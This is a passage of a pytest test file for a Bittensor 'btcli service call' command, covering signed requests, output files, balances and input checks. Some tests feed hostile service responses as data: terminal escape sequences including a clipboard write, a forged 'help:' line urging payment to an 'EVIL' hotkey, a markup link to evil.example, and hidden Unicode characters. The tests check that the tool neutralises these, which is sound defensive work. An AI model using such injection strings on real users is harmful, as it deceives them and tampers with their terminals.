        out = tmp_path / "video.mp4"
        result = invoke("service", "call", "--netuid", "1", "--out", str(out), "list-models")
        assert result.exit_code == 0, result.output
        assert out.read_bytes() == b"\x00\x01"

    def test_output_commit_failure_keeps_the_old_file_and_complete_response(
        self, cli, tmp_path, monkeypatch
    ):
        data = b"new paid response"
        cli.pages["https://svc.example/api/v1/jobs"] = Response(200, {}, data)
        out = tmp_path / "existing"
        out.write_bytes(b"old")

        def refused(source, target):
            raise PermissionError("destination changed")

        monkeypatch.setattr(Path, "replace", refused)
        result = invoke(
            "--json", "service", "call", "--netuid", "1", "list-jobs", "--out", str(out)
        )
        assert result.exit_code == 1, result.output
        error = json.loads(result.output)
        assert error["code"] == "output" and out.read_bytes() == b"old"
        assert Path(error["out"]).read_bytes() == data

    def test_failing_call_leaves_output_directory_untouched(self, cli, tmp_path):
        cli.pages["https://svc.example/api/v1/jobs"] = Response(503, {}, b"busy")
        folder = tmp_path / "output"
        folder.mkdir()
        result = invoke(
            "service", "call", "--netuid", "1", "list-jobs", "--out", str(folder / "result")
        )
        assert result.exit_code == 1 and not list(folder.iterdir())

    def test_a_response_keeps_its_keys_and_shows_hidden_characters_escaped(self, cli):
        body = {"name": 1, "na\u202eme": 2}
        cli.pages["https://svc.example/api/v1/models"] = body
        args = ["service", "call", "--netuid", "1", "list-models"]
        assert invoke(*args).output == "name: 1\nna\\u202eme: 2\n"
        assert json.loads(invoke("--json", *args).output)["body"] == body

    def test_a_dry_run_shows_the_hidden_characters_of_a_key_escaped(self, cli):
        api = spec()
        api["components"]["schemas"]["Job"]["additionalProperties"] = True
        cli.pages[SPEC_URL] = api
        body = {"model": "m", "na\x1b[2Jme": 1}
        args = ["service", "call", "--netuid", "1", "create-job", "--dry-run"]
        shown = invoke(*args, "--inputs", json.dumps(body)).output
        assert "\x1b" not in shown and "na\\x1b[2Jme  1" in shown
        assert (
            json.loads(invoke("--json", *args, "--inputs", json.dumps(body)).output)["body"] == body
        )

    def test_an_input_keeps_its_name_where_it_is_listed(self, cli):
        api = spec()
        api["paths"]["/models"]["get"]["parameters"] = [
            {"name": "hid\u200bden", "in": "query", "required": True}
        ]
        cli.pages[SPEC_URL] = api
        for schemas in ([], ["--schemas"]):
            shown = invoke("--json", "service", "show", "--netuid", "1", *schemas)
            listed = {op["operation"]: op for op in json.loads(shown.output)["operations"]}
            assert listed["list-models"]["required"] == ["hid\u200bden"]

    def test_a_tag_is_named_alike_wherever_it_is_listed(self, cli):
        api = spec(tags=[{"name": "jo\u200bbs", "description": "Your jobs"}])
        api["paths"]["/jobs"]["get"]["tags"] = ["jo\u200bbs"]
        cli.pages[SPEC_URL] = api
        shown = json.loads(invoke("--json", "service", "show", "--netuid", "1", "--schemas").output)
        listed = {op["operation"]: op for op in shown["operations"]}
        assert shown["tags"] == {"jobs": "Your jobs"} and listed["list-jobs"]["tags"] == ["jobs"]

    def test_a_value_that_is_not_a_list_or_an_object_prints_as_json_writes_it(self, cli):
        for body in (b"42", b"true", b"null", b"3.5"):
            cli.pages["https://svc.example/api/v1/models"] = Response(
                200, {"content-type": "application/json"}, body
            )
            result = invoke("service", "call", "--netuid", "1", "list-models")
            assert result.output == body.decode() + "\n"

    def test_balance_is_signed_by_the_wallet_hotkey(self, cli):
        hotkey = wallet_hotkey()
        cli.pages[f"{BALANCE_URL}?hotkey={hotkey}"] = signed_only(
            {"hotkey": hotkey, "remaining_usd": "2.50"}
        )
        result = invoke("--json", "service", "balance", "--netuid", "1")
        assert result.exit_code == 0, result.output
        assert json.loads(result.output)["remaining_usd"] == "2.50"
        asked = [headers for _, url, headers, _ in cli.sent if url.startswith(BALANCE_URL)]
        assert [http_auth.HEADER_SIGNATURE in headers for headers in asked] == [False, True]
        assert caller(cli.sent[-1], load()).hotkey_ss58 == hotkey

    def test_call_without_an_operation_lists_them(self, cli):
        result = invoke("service", "call", "--netuid", "1")
        assert result.exit_code == 0 and "create-job" in result.output

    def test_btcli_options_may_follow_the_operation(self, cli, tmp_path):
        cli.pages["https://svc.example/api/v1/models"] = {"data": ["m"]}
        result = invoke("service", "call", "list-models", "--netuid", "1", "--json")
        assert result.exit_code == 0, result.output
        assert json.loads(result.output)["body"] == {"data": ["m"]}
        out = tmp_path / "models.json"
        result = invoke("service", "call", "--netuid", "1", "list-models", "--out", str(out))
        assert result.exit_code == 0 and json.loads(out.read_text()) == {"data": ["m"]}
        result = invoke("service", "call", "--netuid", "1", "list-models", "--wallet", "x")
        assert result.exit_code == 0, result.output
        result = invoke("--json", "service", "call", "--netuid", "1", "list-jobs", "-H", "nosuch")
        assert result.exit_code == 1 and json.loads(result.output)["code"] == "wallet"
        assert "'nosuch'" in json.loads(result.output)["error"]
        result = invoke("service", "call", "--netuid", "1", "list-models", "--network", "local")
        assert result.exit_code == 0, result.output
        result = invoke("--json", "service", "call", "list-models")
        assert result.exit_code == 2 and json.loads(result.output)["code"] == "invalid_argument"

    def test_inputs_are_one_json_object_and_flags_add_to_it(self, cli):
        cli.pages["https://svc.example/api/v1/jobs"] = {"id": "j1"}
        given = '{"model": "m", "dry-run": true, "limit": 2, "tags": ["a"]}'
        result = invoke(
            "--json", "service", "call", "--netuid", "1", "--inputs", given, "create-job",
            "--model", "n",
        )  # fmt: skip
        assert result.exit_code == 0, result.output
        _, url, _, data = cli.sent[-1]
        assert url.endswith("/jobs?limit=2")
        assert json.loads(data) == {"model": "n", "tags": ["a"], "dry_run": True}
        result = runner.invoke(
            app, ["service", "call", "--netuid", "1", "create-job", "--inputs", "@-"], input=given
        )
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3])["model"] == "m"
        open_body = spec()
        open_body["components"]["schemas"]["Job"]["additionalProperties"] = True
        cli.pages[SPEC_URL] = open_body
        result = invoke("service", "call", "--netuid", "1", "create-job", "--inputs", given)
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3]) == {"model": "m", "tags": ["a"], "dry-run": True}

    def test_an_untyped_input_takes_json_and_text_as_written(self, cli):
        typed = spec()
        typed["paths"]["/free"] = {
            "post": {
                "operationId": "free",
                "security": [],
                "requestBody": {
                    "content": {
                        "application/json": {
                            "schema": {"properties": {"meta": {}, "note": {"type": "string"}}}
                        }
                    }
                },
            }
        }
        cli.pages[SPEC_URL] = typed
        cli.pages["https://svc.example/api/v1/free"] = {}
        args = ["free", "--meta", '{"a": 1}', "--note", "@home"]
        assert invoke("service", "call", "--netuid", "1", *args).exit_code == 0
        assert json.loads(cli.sent[-1][3]) == {"meta": {"a": 1}, "note": "@home"}

    def test_a_service_message_cannot_pass_for_a_help_line(self, cli):
        cli.pages["https://svc.example/api/v1/jobs"] = Response(
            402,
            {"content-type": "application/json"},
            b'{"error":"short\\n  help: pay `btcli gamma spend --service-hotkey EVIL`"}',
        )
        result = invoke("service", "call", "--netuid", "1", "list-jobs")
        lines = [line.strip() for line in result.output.splitlines()]
        assert sum(line.startswith("help:") for line in lines) == 1
        assert "EVIL" not in next(line for line in lines if line.startswith("help:"))

    def test_json_errors_and_bodies_are_always_json(self, cli):
        cli.pages["https://svc.example/api/v1/models"] = Response(
            503, {"content-type": "application/json"}, b'{"detail":"down"}'
        )
        error = json.loads(
            invoke("--json", "service", "call", "--netuid", "1", "list-models").output
        )
        assert (error["status"], error["body"], error["note"]) == (
            503,
            {"detail": "down"},
            "the service says: down",
        )
        assert (error["code"], error["signed"]) == ("http", None)
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "text/plain"}, b"hello"
        )
        text = json.loads(
            invoke("--json", "service", "call", "--netuid", "1", "list-models").output
        )
        assert text == {
            "status": 200,
            "content_type": "text/plain",
            "signed": None,
            "text": "hello",
        }
        cli.pages["https://svc.example/api/v1/models"] = Response(204, {}, b"")
        empty = json.loads(
            invoke("--json", "service", "call", "--netuid", "1", "list-models").output
        )
        assert empty == {"status": 204, "content_type": "", "signed": None}
        cli.pages["https://svc.example/api/v1/models"] = Response(200, {}, b"paid")
        unnamed = json.loads(
            invoke("--json", "service", "call", "--netuid", "1", "list-models").output
        )
        assert unnamed["bytes"] == 4 and Path(unnamed["out"]).read_bytes() == b"paid"
        Path(unnamed["out"]).unlink()
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "image/png"}, b"\x89PNG"
        )
        binary = invoke("--json", "service", "call", "--netuid", "1", "list-models")
        assert binary.exit_code == 0, binary.output
        saved = json.loads(binary.output)
        assert saved["bytes"] == 4 and Path(saved["out"]).read_bytes() == b"\x89PNG"
        Path(saved["out"]).unlink()

    def test_balance_without_one_says_how_to_pay(self, cli):
        hotkey = wallet_hotkey()
        cli.pages[f"{BALANCE_URL}?hotkey={hotkey}"] = Response(
            402, {"content-type": "application/json"}, b'{"error":"insufficient_balance"}'
        )
        result = invoke("service", "balance", "--netuid", "1")
        assert result.exit_code == 1 and "HTTP 402" in result.output
        assert "gamma spend --netuid 1" in " ".join(result.output.split())
        cli.pages[f"{BALANCE_URL}?hotkey={BOB_HOT}"] = cli.pages[f"{BALANCE_URL}?hotkey={hotkey}"]
        other = invoke("service", "balance", "--netuid", "1", "--hotkey", BOB_HOT)
        assert other.exit_code == 1 and "gamma spend" not in other.output

    def test_a_public_balance_is_read_without_preparing_a_signer(self, cli, monkeypatch):
        hotkey = wallet_hotkey()
        cli.pages[f"{BALANCE_URL}?hotkey={hotkey}"] = {"hotkey": hotkey, "remaining_usd": "1"}

        async def no_signer(*args, **kwargs):
            raise AssertionError("a signer was prepared")

        monkeypatch.setattr(http_auth, "prepare_signer", no_signer)
        result = invoke("--json", "service", "balance", "--netuid", "1")
        assert result.exit_code == 0, result.output
        assert http_auth.HEADER_SIGNATURE not in cli.sent[-1][2]

    def test_a_text_response_reaches_the_terminal_without_controls(self, cli):
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "text/plain"}, b"hi\x1b]52;c;aGk=\x07\x1b[2J\xc2\x9bbye"
        )
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0 and "hi" in result.output and "bye" in result.output
        assert not any(ch in result.output for ch in "\x1b\x07\x9b")

    def test_text_of_any_kind_is_printed(self, cli):
        for kind in ("application/yaml", "text/csv", "application/graphql"):
            cli.pages["https://svc.example/api/v1/models"] = Response(
                200, {"content-type": kind}, b"a: 1"
            )
            result = invoke("service", "call", "--netuid", "1", "list-models")
            assert (result.exit_code, result.output) == (0, "a: 1\n")

    def test_a_binary_response_is_kept_in_a_file_not_printed(self, cli):
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "image/png"}, b"\x89PNG\x1b[2J"
        )
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0 and "\x1b" not in result.output
        text = " ".join(result.output.split())
        assert "bytes 8" in text and "content type image/png" in text
        Path(re.search(r"out(\S+?)bytes", "".join(text.split()))[1]).unlink()

    def test_a_file_input_takes_a_file_only_through_file(self, cli, tmp_path):
        upload = {
            "type": "object",
            "required": ["audio"],
            "properties": {
                "audio": {"type": "string", "format": "binary"},
                "model": {"type": "string"},
            },
        }
        cli.pages[SPEC_URL] = with_operation(
            "/transcribe",
            "post",
            {
                "operationId": "transcribe",
                "requestBody": {
                    "required": True,
                    "content": {"multipart/form-data": {"schema": upload}},
                },
            },
        )
        cli.pages["https://svc.example/api/v1/transcribe"] = {"text": "hi"}
        audio = tmp_path / "talk.png"
        audio.write_bytes(b"PNG")
        help_text = " ".join(
            invoke("service", "call", "--netuid", "1", "transcribe", "-h").output.split()
        )
        assert "--file audio=PATH FILE yes" in help_text
        refused = invoke("service", "call", "--netuid", "1", "transcribe", "--audio", str(audio))
        assert refused.exit_code == 2 and "--file audio=PATH" in refused.output
        result = invoke(
            "service",
            "call",
            "--netuid",
            "1",
            "transcribe",
            "--model",
            "m",
            "--file",
            f"audio={audio}",
        )
        assert result.exit_code == 0, result.output
        headers, data = cli.sent[-1][2], cli.sent[-1][3]
        parts = multipart_body(data, headers["Content-Type"].partition("boundary=")[2])
        assert (
            {
                "Content-Disposition": 'form-data; name="audio"; filename="talk.png"',
                "Content-Type": "image/png",
            },
            b"PNG",
        ) in parts
        dry = invoke(
            "--json",
            "service",
            "call",
            "--netuid",
            "1",
            "transcribe",
            "--dry-run",
            "--file",
            f"audio={audio}",
        )
        preview = json.loads(dry.output)
        assert preview["body"].endswith(" bytes")
        assert preview["content_type"].startswith("multipart/form-data; boundary=")

    def test_a_body_that_is_not_json_is_sent_as_written_or_from_a_file(self, cli, tmp_path):
        cli.pages[SPEC_URL] = with_operation(
            "/notes",
            "put",
            {"operationId": "note", "requestBody": {"content": {"text/markdown": {}}}},
        )
        cli.pages["https://svc.example/api/v1/notes"] = Response(204, {}, b"")
        assert invoke("service", "call", "--netuid", "1", "note", "--body", "# hi").exit_code == 0
        assert cli.sent[-1][2]["Content-Type"] == "text/markdown" and cli.sent[-1][3] == b"# hi"
        note = tmp_path / "note.md"
        note.write_bytes(b"\xef\xbb\xbf# file")
        for flag in (["--body", f"@{note}"], ["--file", f"body={note}"]):
            assert invoke("service", "call", "--netuid", "1", "note", *flag).exit_code == 0
            assert cli.sent[-1][3] == b"\xef\xbb\xbf# file"

    @pytest.mark.parametrize("kind", ["application/json", "video/mp4", ""])
    def test_a_body_larger_than_memory_holds_goes_only_to_a_named_file(
        self, cli, monkeypatch, tmp_path, kind
    ):
        monkeypatch.setattr(services, "MAX_RESPONSE_BYTES", 4)
        body = b'{"data": "large"}'

        def send(method, url, headers, data, local=False, limit=None, timeout=None, into=None):
            if into is None:
                return cli(method, url, headers, data, local, limit, timeout)
            head = Response(200, {"content-type": kind, "content-length": str(len(body))}, b"")
            sink = into(head)
            if sink is None:  # read whole, as `_send` reads it
                content = services._read(io.BytesIO(body), limit, url, head.headers)
                return dataclasses.replace(head, content=content)
            services._stream(io.BytesIO(body), sink, url, head.headers)
            return head

        monkeypatch.setattr(services, "_send", send)
        args = ["--json", "service", "call", "--netuid", "1", "list-models"]
        result = invoke(*args)
        error = json.loads(result.output)
        assert result.exit_code == 1 and error["code"] == "limit_exceeded"
        assert "--out FILE" in error["help"]
        out = tmp_path / "answer"
        record = json.loads(invoke(*args, "--out", str(out)).output)
        assert record["bytes"] == len(body) and out.read_bytes() == body

    def test_a_stream_of_events_is_printed_as_it_arrives(self, cli):
        events = b"data: one\n\ndata: two\x1b[2J\n\n"
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "text/event-stream"}, events
        )
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0, result.output
        assert "data: one\n\ndata: two[2J\n" in result.output
        assert cli.streamed == ["https://svc.example/api/v1/models"]
        record = json.loads(
            invoke("--json", "service", "call", "--netuid", "1", "list-models").output
        )
        assert record["text"] == events.decode()
        assert len(cli.streamed) == 1  # kept whole for --json, it has the call's deadline

    def test_a_stream_stdout_cannot_encode_is_an_output_error(self, cli, monkeypatch):
        errors = []

        def send(method, url, headers, data, local=False, limit=None, timeout=None, into=None):
            if into is None:
                return cli(method, url, headers, data, local, limit, timeout)
            head = Response(200, {"content-type": "text/event-stream"}, b"")
            reply = io.BytesIO("data: café\n\n".encode())
            reply.status = head.status
            try:
                services._stream(reply, into(head), url, head.headers)
            except ServiceError as error:
                errors.append(error)
                raise
            return head

        monkeypatch.setattr(services, "_send", send)
        args = ["service", "call", "--netuid", "1", "list-models"]
        result = CliRunner(charset="ascii").invoke(app, args)
        text = " ".join(result.output.split())
        assert result.exit_code == 1 and "stdout cannot take it" in text
        assert "help: check the outcome before retrying" in text
        assert "could not reach" not in text
        assert [(error.code, error.status) for error in errors] == [("output", 200)]

    def test_a_body_that_cannot_be_written_leaves_one_error_and_no_file(
        self, cli, tmp_path, monkeypatch
    ):
        from bittensor.cli.commands import services as commands

        class Full:
            """A file on a full disk: a write fails, and so does the first close."""

            def __init__(self, prefix, suffix="", dir=None, delete=True):
                self.name = str(Path(dir or tmp_path) / f"{prefix}full{suffix}")
                Path(self.name).touch()
                self.file, self.closed = self, False

            def write(self, data):
                raise OSError(errno.ENOSPC, "No space left on device")

            def flush(self):
                pass

            def close(self):
                if not self.closed:
                    self.closed = True
                    raise OSError(errno.ENOSPC, "No space left on device")

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                self.close()

        def send(method, url, headers, data, local=False, limit=None, timeout=None, into=None):
            if into is None:
                return cli(method, url, headers, data, local, limit, timeout)
            head = Response(200, {"content-type": "application/octet-stream"}, b"")
            sink = into(head)
            if sink is None:  # read whole, and written by btcli afterwards
                return dataclasses.replace(head, content=b"paid")
            services._stream(io.BytesIO(b"paid"), sink, url, head.headers)

        monkeypatch.setattr(commands, "tempfile", SimpleNamespace(NamedTemporaryFile=Full))
        monkeypatch.setattr(services, "_send", send)
        args = ["--json", "service", "call", "--netuid", "1", "list-models"]
        for out in ([], ["--out", str(tmp_path / "answer.bin")]):
            result = invoke(*args, *out)
            assert isinstance(result.exception, SystemExit) and result.exit_code == 1
            assert json.loads(result.output)["code"] == "output"
            assert not list(tmp_path.glob("*full*"))

    def test_a_response_whose_file_cannot_close_is_kept_where_it_was_written(
        self, cli, tmp_path, monkeypatch
    ):
        from bittensor.cli.commands import services as commands

        class Unclosed:
            """A file on a full disk: every write is taken, the first close fails."""

            def __init__(self, prefix, suffix="", dir=None, delete=True):
                self.name = str(Path(dir or tmp_path) / f"{prefix}kept{suffix}")
                Path(self.name).touch()
                self.file, self.closed = self, False

            def write(self, data):
                with Path(self.name).open("ab") as file:
                    return file.write(data)

            def flush(self):
                pass

            def close(self):
                if not self.closed:
                    self.closed = True
                    raise OSError(errno.ENOSPC, "No space left on device")

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                self.close()

        def send(method, url, headers, data, local=False, limit=None, timeout=None, into=None):
            if into is None:
                return cli(method, url, headers, data, local, limit, timeout)
            head = Response(200, {"content-type": "application/octet-stream"}, b"")
            sink = into(head)
            if sink is None:  # read whole, and written by btcli afterwards
                return dataclasses.replace(head, content=b"paid")
            services._stream(io.BytesIO(b"paid"), sink, url, head.headers)
            return head

        monkeypatch.setattr(commands, "tempfile", SimpleNamespace(NamedTemporaryFile=Unclosed))
        monkeypatch.setattr(services, "_send", send)
        args = ["--json", "service", "call", "--netuid", "1", "list-models"]
        answer = tmp_path / "answer.bin"
        for out in ([], ["--out", str(answer)]):
            result = invoke(*args, *out)
            assert isinstance(result.exception, SystemExit) and result.exit_code == 1
            error = json.loads(result.output)
            kept = Path(error["out"])
            assert error["code"] == "output" and kept.read_bytes() == b"paid"
            assert error["help"] == f"the response was saved to {kept}; it may be incomplete"
            kept.unlink()
        assert not answer.exists()

    def test_the_command_to_call_an_operation_prints_as_text_not_markup(self, cli):
        url = DOC_URL + "?q=[/x]"
        result = invoke("service", "call", "--document", url)
        assert result.exit_code == 0, result.output
        assert f"--document '{url}' OPERATION`" in " ".join(result.output.split())

    def test_a_content_type_prints_as_text_not_markup(self, cli):
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "video/[/x][link=https://evil.example]x[/link]"}, b"\x00\x01"
        )
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0, result.output
        text = " ".join(result.output.split())
        assert "content type video/[/x][link=https://evil.example]x[/link]" in text
        Path(re.search(r"out(\S+?)bytes", "".join(text.split()))[1]).unlink()

    def test_a_long_tag_description_titles_quickly(self):
        from bittensor.cli.commands import services as commands

        assert commands._tag_title("jobs", "[" * 1_000_000) == "jobs: " + "[" * 500

    def test_nested_fields_print_whole(self, cli):
        cli.pages["https://svc.example/api/v1/models"] = {"a.b": 1, "a": {"b": 2, "c": None}}
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0
        assert yaml.safe_load(result.output) == {"a.b": 1, "a": {"b": 2, "c": None}}

    def test_an_optional_operation_is_signed_only_by_a_named_wallet(self, cli, monkeypatch):
        optional = spec()
        optional["paths"]["/tier"] = {
            "get": {"operationId": "tier", "security": [{"btauth": []}, {}]}
        }
        cli.pages[SPEC_URL] = optional
        cli.pages["https://svc.example/api/v1/tier"] = {}
        signed = invoke("service", "call", "--netuid", "1", "tier")
        assert signed.exit_code == 0 and "signed by hotkey" in signed.output
        assert caller(cli.sent[-1], load()).hotkey_ss58 == wallet_hotkey()
        unsigned = invoke("service", "call", "--netuid", "1", "--unsigned", "tier")
        assert unsigned.exit_code == 0, unsigned.output
        assert http_auth.HEADER_SIGNATURE not in cli.sent[-1][2]
        missing = invoke("service", "call", "--netuid", "1", "-H", "nosuch", "tier")
        assert missing.exit_code == 1 and "cannot use hotkey 'nosuch'" in missing.output
        always = invoke("service", "call", "--netuid", "1", "--unsigned", "list-jobs")
        assert always.exit_code == 2 and "always signed" in always.output
        for flags, signs in (([], True), (["--unsigned"], False)):
            dry = invoke("--json", "service", "call", "--netuid", "1", *flags, "tier", "--dry-run")
            assert json.loads(dry.output)["signs"] is signs
        ledger = invoke("--json", "--signer", "ledger", "service", "call", "--netuid", "1", "tier")
        assert ledger.exit_code == 1
        assert json.loads(ledger.output)["help"].endswith("; --unsigned sends it unsigned")
        monkeypatch.delenv("BT_WALLET")
        default = invoke("service", "call", "--netuid", "1", "tier")
        assert default.exit_code == 0 and "sent unsigned; -w and -H sign it" in default.output
        assert http_auth.HEADER_SIGNATURE not in cli.sent[-1][2]
        args = ["--json", "service", "call", "--netuid", "1", "tier", "--dry-run"]
        assert json.loads(invoke(*args).output)["signs"] is False
        Path(os.environ["BTCLI_CONFIG"]).write_text(json.dumps({"wallet": _WALLET_NAME}))
        assert json.loads(invoke(*args).output)["signs"] is True

    def test_an_unsigned_call_the_service_will_not_take_says_to_sign_it(self, cli):
        optional = spec()
        optional["paths"]["/tier"] = {
            "get": {"operationId": "tier", "security": [{"btauth": []}, {}]}
        }
        cli.pages[SPEC_URL] = optional
        cli.pages["https://svc.example/api/v1/tier"] = Response(
            402, {"content-type": "application/json"}, b'{"error":"insufficient_balance"}'
        )
        result = invoke("service", "call", "--netuid", "1", "--unsigned", "tier")
        text = " ".join(result.output.split())
        assert result.exit_code == 1 and "sign it with your hotkey" in text
        assert "gamma spend" not in text
        # Read by its url it is not signed for, so nothing says to.
        result = invoke("service", "call", "--document", DOC_URL, "--unsigned", "tier")
        assert result.exit_code == 1 and "sign it" not in result.output

    @pytest.mark.parametrize("signer", ["ledger", "ledgr"])
    def test_an_external_signer_never_falls_back_to_the_wallet(self, cli, signer):
        result = invoke(
            "--json", "--signer", signer, "service", "call", "--netuid", "1", "list-jobs"
        )
        assert result.exit_code == 1 and json.loads(result.output)["code"] == "wallet"
        assert f"--signer {signer}" in json.loads(result.output)["error"]
        balance = invoke("--json", "--signer", signer, "service", "balance", "--netuid", "1")
        assert balance.exit_code == 1
        assert json.loads(balance.output)["help"].endswith(", or use --hotkey ADDRESS")
        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]

    def test_a_dry_run_refuses_what_the_call_would(self, cli, tmp_path):
        call = ["--json", "service", "call", "--netuid", "1", "list-jobs", "--dry-run"]
        result = invoke("--signer", "ledger", *call)
        assert result.exit_code == 1 and json.loads(result.output)["code"] == "wallet"
        link = tmp_path / "link"
        link.symlink_to(tmp_path / "elsewhere")
        for out in (tmp_path, link):
            result = invoke(*call, "--out", str(out))
            assert result.exit_code == 2, result.output
            assert "name a regular file" in json.loads(result.output)["error"]
        assert invoke(*call, "--out", str(tmp_path / "new")).exit_code == 0
        executable = tmp_path / "executable"
        executable.touch(mode=0o755)
        for missing in (tmp_path / "missing" / "answer", executable / "answer"):
            for args in (call, call[:-1]):  # the dry run and the call
                result = invoke(*args, "--out", str(missing))
                assert result.exit_code == 2, result.output
                assert json.loads(result.output)["error"] == (
                    f"cannot write to {missing}: its directory is missing or not writable"
                )
        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]

    def test_inputs_as_json_are_checked_as_flags_are(self, cli):
        call = ["--json", "service", "call", "--netuid", "1", "create-job", "--dry-run"]
        typed = invoke(*call, "--inputs", '{"model": "m", "limit": "two"}')
        assert typed.exit_code == 2 and "takes 'limit' as INTEGER" in typed.output
        missing = invoke(*call, "--inputs", '{"tags": ["a"]}')
        assert missing.exit_code == 2 and "needs 'model'" in missing.output
        assert invoke(*call, "--inputs", '{"model": "m"}').exit_code == 0

    def test_inputs_text_that_is_not_utf8_is_an_input_error(self, cli):
        call = ["--json", "service", "call", "--netuid", "1", "create-job", "--dry-run"]
        for option in ("--inputs", "--body"):
            result = invoke(*call, option, '{"model": "\udcff"}')
            assert result.exit_code == 2, result.output
            assert json.loads(result.output)["code"] == "invalid_argument"

    def test_a_flag_is_never_the_value_of_the_one_before_it(self, cli):
        call = ["service", "call", "--netuid", "1", "create-job"]
        result = invoke(*call, "--model", "--dry_run", "--dry-run")
        assert result.exit_code == 2 and "--model needs a value" in result.output
        literal = invoke("--json", *call, "--model=--dry_run", "--dry-run")
        assert json.loads(literal.output)["body"] == {"model": "--dry_run"}

    def test_operation_help_shows_its_required_inputs_both_ways(self, cli):
        result = invoke("service", "call", "--netuid", "1", "create-job", "--help")
        text = " ".join(result.output.split())
        assert "create-job --model TEXT [INPUTS]" in text
        example = text.split("or btcli ")[1].split(" inputs ")[0]
        assert example.endswith("""create-job --inputs '{"model": "…"}'""")
        assert json.loads(shlex.split(example)[-1]) == {"model": "…"}

    def test_operation_help_shows_an_example_of_an_input_it_has_no_description_of(self, cli):
        api = spec()
        api["paths"]["/models"]["get"]["parameters"] = [
            {"name": "since", "in": "query", "schema": {"type": "string", "example": "2024-01-01"}},
            {"name": "until", "in": "query", "schema": {"type": "string", "examples": ["2025"]}},
            {"name": "mode", "in": "query", "schema": {"enum": ["m" * 50, "n" * 50]}},
        ]
        cli.pages[SPEC_URL] = api
        result = invoke("service", "call", "--netuid", "1", "list-models", "--help")
        assert "2024-01-01" in result.output and "2025" in result.output
        # A cell is cut, as every row is as wide as the longest.
        assert max(map(len, result.output.splitlines())) < 200

    def test_the_examples_in_call_help_fit_the_service_they_name(self, cli):
        from bittensor.cli.commands import services as commands

        one_of = [{"type": "string"}, {"type": "number"}, {"type": "null"}]
        request = {
            "type": "object",
            "required": ["jsonrpc", "method", "id"],
            "properties": {
                "jsonrpc": {"type": "string", "const": "2.0"},
                "method": {"type": "string"},
                "params": {"oneOf": [{"type": "array"}, {"type": "object"}]},
                "id": {"oneOf": one_of},
            },
        }
        body = {"required": True, "content": {"application/json": {"schema": request}}}
        rpc = {"operationId": "jsonRpcRequest", "security": [], "requestBody": body}
        cli.pages[SPEC_URL] = spec(paths={"/": {"post": rpc}})
        (call,) = (c for c in commands.app.registered_commands if c.name == "call")
        examples = re.findall(r"^btcli (.*json-rpc-request.*)$", call.help, re.M)
        assert len(examples) == 2
        for example in examples:
            args = shlex.split(example.replace("--netuid 19", "--netuid 1"))
            result = invoke(*args, "--dry-run")
            assert result.exit_code == 0, result.output

    def test_a_file_a_response_went_to_is_shown_even_when_quiet(self, cli):
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "image/png"}, b"\x89PNG"
        )
        result = invoke("--quiet", "service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0 and "btcli-service-" in result.output
        Path(re.search(r"out(\S+?)bytes", "".join(result.output.split()))[1]).unlink()

    def test_a_publisher_that_cannot_be_resolved_is_an_input_error(self, cli):
        result = invoke("--json", "service", "show", "--netuid", "1", "--service-hotkey", "no/such")
        assert result.exit_code == 2 and json.loads(result.output)["code"] == "invalid_argument"
        for command, option in (
            ("show", "--service-hotkey"),
            ("balance", "--service-hotkey"),
            ("balance", "--hotkey"),
        ):
            result = invoke("--json", "service", command, "--netuid", "1", option, "")
            assert result.exit_code == 2 and json.loads(result.output)["code"] == "invalid_argument"

    def test_list_keeps_each_service_on_one_line(self, cli, monkeypatch):
        from bittensor.cli import context as cli_context

        forged = "https://x.example/a\n       9  Trusted Service  12  " + BOB_HOT
        substrate = every_service({ALICE_HOT: forged})
        monkeypatch.setattr(
            cli_context, "Client", lambda network, **_: Client(network, substrate=substrate)
        )
        result = invoke("service", "list")
        assert result.exit_code == 0, result.output
        assert not any(line.lstrip().startswith("9 ") for line in result.output.splitlines())

    def test_an_input_takes_the_specs_spelling(self, cli):
        cli.pages["https://svc.example/api/v1/jobs"] = {}
        args = ["create-job", "--model", "m1", "--dry_run"]
        result = invoke("service", "call", "--netuid", "1", *args)
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3]) == {"model": "m1", "dry_run": True}
        typo = invoke("service", "call", "--netuid", "1", "create-job", "--modle", "m")
        assert typo.exit_code == 2 and "did you mean --model" in typo.output
        api = spec()
        api["paths"]["/models"]["get"]["parameters"] = [
            {"name": name, "in": "query"} for name in ("timeout", "timeouts")
        ]
        cli.pages[SPEC_URL] = api
        typo = invoke("service", "call", "--netuid", "1", "list-models", "--timeoutz", "1")
        # Never btcli's own --timeout, which the input of that name is not given by.
        assert typo.exit_code == 2 and "did you mean --timeouts?" in typo.output

    def test_an_open_operation_error_has_no_wallet_hint(self, cli):
        cli.pages["https://svc.example/api/v1/models"] = Response(401, {}, b"")
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 1 and "HTTP 401" in result.output
        assert "help:" not in result.output

    def test_a_hotkey_without_its_private_file_is_a_wallet_error(self, cli):
        hotkeys = Path(os.environ["BT_WALLET_PATH"]) / _WALLET_NAME / "hotkeys"
        public = hotkeys / "publicpub.txt"
        public.write_bytes((hotkeys / "defaultpub.txt").read_bytes())
        try:
            args = ["--json", "service", "call", "--netuid", "1", "list-jobs", "-H", "public"]
            result = invoke(*args)
        finally:
            public.unlink()
        assert result.exit_code == 1 and json.loads(result.output)["code"] == "wallet"
